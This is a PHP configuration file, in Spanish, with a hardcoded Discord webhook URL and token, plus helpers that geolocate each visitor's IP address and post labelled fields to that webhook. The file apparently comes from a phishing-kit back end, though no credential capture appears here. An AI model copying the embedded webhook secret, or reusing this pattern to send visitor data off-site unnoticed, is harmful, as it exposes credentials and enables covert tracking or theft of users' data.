<?php
// config.php

define('DISCORD_WEBHOOK_URL', 'https://discord.com/api/webhooks/1481624082540658840/QWw6kIxVLhrNvWDaPnc9N7HPQSOXYyVbVMSUzypouyx4DrlN99_AmuGkEmXnxB9JZ-93');

function get_real_ip() {
    $headers = [
        'HTTP_CF_CONNECTING_IP',
        'HTTP_X_FORWARDED_FOR',
        'HTTP_X_REAL_IP',
        'HTTP_CLIENT_IP',
        'REMOTE_ADDR'
    ];
    foreach ($headers as $header) {
        if (!empty($_SERVER[$header])) {
            $ips = explode(',', $_SERVER[$header]);
            $ip = trim($ips[0]);
            if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
                return $ip;
            }
        }
    }
    return $_SERVER['REMOTE_ADDR'] ?? 'Desconocida';
}

function get_location($ip) {
    $data = @json_decode(file_get_contents("http://ip-api.com/json/{$ip}?fields=status,country,countryCode,regionName,city,isp,query"));
    if ($data && $data->status === 'success') {
        $flags = [
            'VE'=>'🇻🇪','US'=>'🇺🇸','CO'=>'🇨🇴','MX'=>'🇲🇽','AR'=>'🇦🇷','PE'=>'🇵🇪',
            'CL'=>'🇨🇱','EC'=>'🇪🇨','BR'=>'🇧🇷','PA'=>'🇵🇦','DO'=>'🇩🇴','BO'=>'🇧🇴',
            'PY'=>'🇵🇾','UY'=>'🇺🇾','GT'=>'🇬🇹','HN'=>'🇭🇳','SV'=>'🇸🇻','NI'=>'🇳🇮',
            'CR'=>'🇨🇷','CU'=>'🇨🇺','ES'=>'🇪🇸','DE'=>'🇩🇪','FR'=>'🇫🇷','IT'=>'🇮🇹',
            'GB'=>'🇬🇧','PT'=>'🇵🇹','CA'=>'🇨🇦','CN'=>'🇨🇳','RU'=>'🇷🇺',
        ];
        $flag = $flags[$data->countryCode] ?? '🌐';
        $ciudad   = $data->city        ?? 'Desconocida';
        $region   = $data->regionName  ?? '';
        $pais     = $data->country     ?? '';
        $isp      = $data->isp         ?? '';
        return [
            'linea'  => "$flag $ciudad, $region — $pais",
            'isp'    => $isp,
            'ip'     => $ip,
            'flag'   => $flag,
        ];
    }
    return [
        'linea' => '🌐 Ubicación desconocida',
        'isp'   => '',
        'ip'    => $ip,
        'flag'  => '🌐',
    ];
}

function enviarADiscord($titulo, $campos, $color = 0xeb1c24) {
    $content = "**$titulo**\n";
    foreach ($campos as $name => $value) {
        if ($value !== '' && $value !== null) {
            $content .= "> **$name**: $value\n";
        }
    }

    $json_data = json_encode([
        "content" => $content
    ], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);

    $ch = curl_init(DISCORD_WEBHOOK_URL);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-type: application/json']);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    $response = curl_exec($ch);
    curl_close($ch);

    return $response;
}
?>
